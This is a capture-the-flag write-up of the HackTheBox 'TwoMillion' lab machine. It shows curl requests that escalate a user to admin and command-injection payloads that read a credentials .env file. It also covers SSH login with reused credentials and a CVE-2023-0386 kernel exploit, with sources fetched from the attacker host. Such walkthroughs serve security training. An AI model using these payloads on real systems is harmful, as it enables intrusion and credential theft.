# **TwoMillion - HackTheBox Writeup**

| **Detail** | **Info** |
| --- | --- |
| Machine | TwoMillion |
| OS | Linux (Ubuntu) |
| Difficulty | Easy |
| Date Solved | 28 August 2026 |
| Link | [HTB-TwoMillion](https://www.hackthebox.com/machines/twomillion) |

## Executive Summary
TwoMillion is an easy Linux machine which has a theme around the original HackTHeBox platform. Initial foothold begins with reverse engineering an obfuscated JavaScript on the ```/invite``` page. The script is obfuscated using Base36 encoding and two important API endpoints are revealed. Through those endpoints, an invite code can be generated and registered. The new user account reveals several other API endpoints, where some of them are reserved for admins. A Broken Access Control vulnerability in ```/api/v1/admin/settings/update``` allows a regular user to escalate account to admin by sending a crafted PUT request. With admin access, the VPN generation endpoint is found to pass username parameter directly to a system command without sanitization. Thus, allowing a command injection. RCE as ```www-data``` enables the search for a .env file which exposes database credentials reused on SSH. From there on, the **user flag** can be retrieved. An email is found on SSH which reveals the next vulnerability which is **CVE-2023-0386**, an OverlayFS/FUSE kernel vulnerability affecting Linux kernels below 6.2. Using a PoC for that CVE, root shell is gained and **root flag** retrieved.

TwoMillion is an Easy-rated Linux machine themed around the original HackTheBox platform. Initial access begins with reverse-engineering obfuscated JavaScript on the /invite page — a packer-obfuscated script using Base36 encoding reveals two API endpoints. Calling the generation endpoint returns a ROT13-encoded message pointing to an invite code generator. Using the generated invite code to register an account reveals an internal API listing that exposes admin-only endpoints. A Broken Access Control vulnerability in /api/v1/admin/settings/update allows a regular user to escalate their own account to admin by sending a crafted PUT request. With admin access, the VPN generation endpoint is found to pass the username parameter directly to a system command without sanitization — a Command Injection vulnerability. This gives Remote Code Execution as www-data, and a .env file in the web root exposes plaintext database credentials that are reused on SSH, granting access as admin. Privilege escalation exploits CVE-2023-0386, an OverlayFS/FUSE kernel vulnerability affecting Linux kernels below 6.2, to gain a root shell.

## Tools Used
- **nmap** - Network exploration and port scanning
- **curl** - API interaction and command injection
- **ffuf** - Directory enumeration
- **CVE-2023-0386 PoC** - OverlayFS kernel privilege escalation

## Reconnaissance
Full port scan with OS and service mapping:
```bash
nmap -p- -sV -O -T4 10.129.229.66
```
```bash
22/tcp    open     ssh        OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp    open     http       nginx
960/tcp   filtered unknown
6842/tcp  filtered netmo-http
30360/tcp filtered unknown
33420/tcp filtered unknown
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
```

Several ports are shown, which includes SSH(22), HTTP(80), and other unknown filtered services. The filtered ports (960, 6842, 30360, 33420) are probably just noise and not part of the attack surface.

Mapped the target ip locally first, then opened the web. The website shows a custom replica of HackTheBox site.
![Website](images/1.png)

The website has two interesting potential attack vectors, found in Join Page and Login Page. There is also an email ```info@hackthebox.eu``` that might be useful.

## Enumeration
### Directory Scanning
Attempted to do a directory enumeration using ```ffuf```, ignored scans with size of 162 since they are false positives.
```bash
ffuf -u http://2million.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -fs 162
```
```bash
api                     [Status: 401, Size: 0, Words: 1, Lines: 1, Duration: 69ms]
home                    [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 134ms]
invite                  [Status: 200, Size: 3859, Words: 1363, Lines: 97, Duration: 78ms]
login                   [Status: 200, Size: 3704, Words: 1365, Lines: 81, Duration: 71ms]
logout                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 195ms]
register                [Status: 200, Size: 4527, Words: 1512, Lines: 95, Duration: 131ms]
:: Progress: [4614/4614] :: Job [1/1] :: 269 req/sec :: Duration: [0:00:17] :: Errors: 0 ::
```

Found a new directory unaccessible from navigating the web normally: ```.../register```.

Also attempted a sub-domain discovery with ```ffuf```, but no results.
```bash
ffuf -u http://2million.htb -H "Host: FUZZ.2million.htb" -w /usr/share/wordlists/dirb/common.txt -fs 162
```

### Javascript Reverse Engineering
Navigated to the ```.../register``` page, but unable to sign up because I didn't have a code.
![Register Page](images/2.png)

Skimmed the web once more and noticed something in the FAQ section, the first challenge is to get an invite code which can be done at page ```.../invite```.
![Invite Page](images/3.png)

Opened browser developer tools on ```/invite``` page and started exploring for any valuable information from Debugger and Network.

The code validation seems to be done on backend by ```inviteapi.min.js```.
```javascript
eval(function(p,a,c,k,e,d){e=function(c){return c.toString(36)};if(!''.replace(/^/,String)){while(c--){d[c.toString(a)]=k[c]||c.toString(a)}k=[function(e){return d[e]}];e=function(){return'\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c])}}return p}('1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}',24,24,'response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify'.split('|'),0,{}))
```

This snippet shows that the JS response is using a **packer obfuscator** with **Base36** encoding because of this code snippet:
```
eval(function(p,a,c,k,e,d){e=function(c){return c.toString(36)}
```

Before the JS response could be interpreted, the word array had to be mapped out first.
```
response|function|log|console|code|dataType|json|POST|formData|ajax|type|url|success|api/v1|invite|error|data|var|verifyInviteCode|makeInviteCode|how|to|generate|verify
```
```
Index 0 = 0 = response
Index 1 = 1 = function
Index 2 = 2 = log
Index 3 = 3 = console
Index 4 = 4 = code
Index 5 = 5 = dataType
Index 6 = 6 = json
Index 7 = 7 = POST
Index 8 = 8 = formData
Index 9 = 9 = ajax
Index 10 = a = type
Index 11 = b = url
Index 12 = c = success
Index 13 = d = api/v1
Index 14 = e = invite
Index 15 = f = error
Index 16 = g = data
Index 17 = h = var
Index 18 = i = verifyInviteCode
Index 19 = j = makeInviteCode
Index 20 = k = how
Index 21 = l = to
Index 22 = m = generate
Index 23 = n = verify
``` 

Took the interest part of the JS:
```bash
'1 i(4){h 8={"4":4};$.9({a:"7",5:"6",g:8,b:\'/d/e/n\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}1 j(){$.9({a:"7",5:"6",b:\'/d/e/k/l/m\',c:1(0){3.2(0)},f:1(0){3.2(0)}})}'
```

Substituting all placeholders in the obfuscated string produces two JavaScript functions:
```javascript
function verifyInviteCode(code) {
    var formData = {"code": code};
    $.ajax({
        type: "POST",
        dataType: "json",
        data: formData,
        url: '/api/v1/invite/verify',
        success: function(response) { console.log(response) },
        error: function(response) { console.log(response) }
    })
}

function makeInviteCode() {
    $.ajax({
        type: "POST",
        dataType: "json",
        url: '/api/v1/invite/how/to/generate',
        success: function(response) { console.log(response) },
        error: function(response) { console.log(response) }
    })
}
```

### Invite Code Generation
With information on those two functions, it is now possible to generate an invite code through a series of api calls.
```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate
```
```json
{"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb \/ncv\/i1\/vaivgr\/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."} 
```

The response states that the message is encoded with **ROT13**. Decoding it will reveal this:
![ROT13 Message](images/4.png)

The message pointed to another api which can generate an invite code.
```bash
curl -X POST http://2million.htb/api/v1/invite/generate
```
```bash
{"0":200,"success":1,"data":{"code":"TzFGREMtVENCVVctNkkxRUEtWk83WEw=","format":"encoded"}} 
```

Decoded the Base64 invite code.
```bash
echo "TzFGREMtVENCVVctNkkxRUEtWk83WEw=" | base64 -d
```
```bash
O1FDC-TCBUW-6I1EA-ZO7XL
```

When the invite code is entered, it leads back to page ```/registration```.

Filled in the necessary info on the registration form.
![Registration Form](images/5.png)

## Exploitation
### Broken Access Control
A dashboard is presented after logging in, some features and pages are restricted.
![Internal Dashboard](images/6.png)

Explored the whole website and the only suspicious tab is on HTB Lab Access tab. 
![Lab Access Tab](images/7.png)

The buttons triggered a download of an .ovpn file.

Tried to enumerate every possible api calls that can be made as an authenticated user.
```bash
curl -b "PHPSESSID=akoa055delsribgkc0ius2oesl" http://2million.htb/api/v1
```
```bash
{"v1":{"user":{"GET":{"\/api\/v1":"Route List","\/api\/v1\/invite\/how\/to\/generate":"Instructions on invite code generation","\/api\/v1\/invite\/generate":"Generate invite code","\/api\/v1\/invite\/verify":"Verify invite code","\/api\/v1\/user\/auth":"Check if user is authenticated","\/api\/v1\/user\/vpn\/generate":"Generate a new VPN configuration","\/api\/v1\/user\/vpn\/regenerate":"Regenerate VPN configuration","\/api\/v1\/user\/vpn\/download":"Download OVPN file"},"POST":{"\/api\/v1\/user\/register":"Register a new user","\/api\/v1\/user\/login":"Login with existing user"}},"admin":{"GET":{"\/api\/v1\/admin\/auth":"Check if user is admin"},"POST":{"\/api\/v1\/admin\/vpn\/generate":"Generate VPN for specific user"},"PUT":{"\/api\/v1\/admin\/settings\/update":"Update user settings"}}}}
```

Interestingly, there were some api endpoints open for admin level users.
```bash
"admin":
{
    "GET":{"\/api\/v1\/admin\/auth":"Check if user is admin"},
    "POST":{"\/api\/v1\/admin\/vpn\/generate":"Generate VPN for specific user"},
    "PUT":{"\/api\/v1\/admin\/settings\/update":"Update user settings"}
}
```

The third endpoint is exploitable, since the current user account can be upgraded to admin.

Attempted to send a test request to find the required parameters.
```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json"
```
```bash
{"status":"danger","message":"Missing parameter: email"}
```

Missing parameter ```email```.

Added the email used to create the account for the parameter.
```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json" -d '{"email":"user@htb.com"}'
```
```bash
{"status":"danger","message":"Missing parameter: is_admin"}
```

Another parameter is required, set ```is_admin``` to 1 or TRUE.
```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json" -d '{"email":"user@htb.com","is_admin":1}'
```
```bash
{"id":13,"username":"user","is_admin":1}
```

Account is sucessfully upgraded to an **admin**.
```bash
curl -b "PHPSESSID=akoa055delsribgkc0ius2oesl" http://2million.htb/api/v1/admin/auth
```
```bash
{"message":true}
```

The endpoint should have verified the requesting user's current privilege level before accepting changes to ```is_admin```.

### Command Injection
Generated the VPN for admin.
```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json"
```
```bash
{"status":"danger","message":"Missing parameter: username"}
```

Added parameter ```username``` and VPN is generated.
```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json" -d '{"username":"user"}'
```
```bash
...
<ca>
-----BEGIN CERTIFICATE-----
MIIGADCCA+igAwIBAgIUQxzHkNyCAfHzUuoJgKZwCwVNjgIwDQYJKoZIhvcNAQEL
...
```

The username parameter appeared to be passed directly to a system command. This was tested by injecting a semicolon-delimited command.
```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json" -d '{"username":"user;whoami;"}'
```

It returns:
```bash
www-data
```

### Credentials Extraction
Tried to check whether there is an ```.env``` file and found credentials 
```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=akoa055delsribgkc0ius2oesl" -H "Content-Type: application/json" -d '{"username":"user;cat /var/www/html/.env;"}'
```
```bash
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

Checked whether credential for admin is reused on SSH aswell.
```bash
ssh admin@2million.htb
```

Grabbed **user flag**.
![User Flag](images/8.png)

## Privilege Escalation
Upon SSH login, there is an email notification.
```bash
You have mail.
Last login: Wed Aug 26 07:18:58 2026 from 10.10.15.133
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

admin@2million:~$
```

Read email:
```bash
cat /var/mail/admin
```
```bash
From: ch4p <ch4p@2million.htb>
To: admin <admin@2million.htb>
Cc: g0blin <g0blin@2million.htb>
Subject: Urgent: Patch System OS
Date: Tue, 1 June 2023 10:45:22 -0700
Message-ID: <9876543210@2million.htb>
X-Mailer: ThunderMail Pro 5.2

Hey admin,

I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

HTB Godfather
```

The email names several vulnerabilities on the web's OS kernel version, specifically Linux kernel related CVEs.

Searched for CVEs related to OverlayFS/FUSE and found **CVE-2023-0386**. Linux kernels with a version lower than 6.2 is vulnerable to this CVE.

CVE-2023-0386 is a Linux kernel vulnerability in the OverlayFS filesystem implementation. It allows an unprivileged user to copy a SUID binary into an OverlayFS mount using a FUSE filesystem, bypassing the normal permission check that would strip the SUID bit. Since the kernel fails to verify the caller's capabilities during the copy operation, the SUID bit is preserved, creating a root-owned SUID binary accessible to the attacker.

Checked kernel version and confirmed its vulnerability.
```bash
uname -a
```
```bash
Linux 2million 5.15.70-051570-generic #202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
```

### PoC
Found and used a PoC from GitHub:
```bash
git clone https://github.com/sxlmnwb/CVE-2023-0386
cd CVE-2023-0386
```
 
Compilation on my Kali VM failed due to FUSE2/FUSE3 library incompatibility, Kali ships with FUSE3 while the PoC targets FUSE2 APIs. The solution was to compile on the target machine directly, which has FUSE2 installed.
 
The source files were transferred to the target machine.

On Kali, serve the files:
```bash
python3 -m http.server 8080
```

On target machine, download the files
```bash
cd /tmp
mkdir cve && cd cve
wget http://10.10.15.133:8080/fuse.c
wget http://10.10.15.133:8080/exp.c
wget http://10.10.15.133:8080/getshell.c
wget http://10.10.15.133:8080/Makefile
```
 
The Makefile was compiled on the target, which has the matching FUSE2 libraries:
```bash
make
```
 
```
gcc fuse.c -o fuse -D_FILE_OFFSET_BITS=64 -static -pthread -lfuse -ldl
gcc -o exp exp.c -lcap
gcc -o gc getshell.c
```
 
Three binaries were produced: ```fuse```, ```exp```, and ```gc```.
 
The exploit requires two simultaneous terminals.

The required directory was created first:
```bash
mkdir -p ovlcap/lower
```
 
SSH Terminal 1: Launch the FUSE filesystem. 
```bash
./fuse ./ovlcap/lower ./gc
```
 
This mounts a FUSE filesystem at ```ovlcap/lower``` that serves ```gc``` (a SUID shell binary) as a file. The FUSE process intercepts read operations and presents the file with SUID permissions.

SSH Terminal 2: Trigger the OverlayFS copy.
```bash
./exp
```
 
```
uid=1000 gid=1000
[+] mount success
-rwsrwxrw 1 nobody nogroup 16096 Jan 1 1970 file
[+] exploit success!
```
 
So `exp` creates an OverlayFS mount using `ovlcap/lower` as the lower layer. It then copies `gc` through OverlayFS, which bypasses the capability check that would normally strip the SUID bit. The kernel writes the file with SUID intact because it incorrectly trusts the FUSE filesystem's reported permissions. The result is a root-owned SUID copy of the shell binary at `/tmp/cve/gc`.
 
The root shell was accessed:
```bash
./gc -p
```

Grabbed the **root flag**.
![Root Flag](images/9.png)

## Lessons Learned
1. Obfuscation on client side still becomes a vulnerability, it is better to put important and sensitive logic on server side.
2. API endpoints should enforce authorization on every requests.
3. Sanitize user input and never pass them directly to system commands.
4. Don't reuse credentials for multiple logins, since it would allow attackers to turn one breach into many.
5. Stay updated to news regarding new CVEs and critical versions. Patch system updates as soon as possible.


## References
- [CVE-2023-0386](https://nvd.nist.gov/vuln/detail/CVE-2023-0386)
- [CVE-2023-0386 Exploit](https://github.com/sxlmnwb/CVE-2023-0386)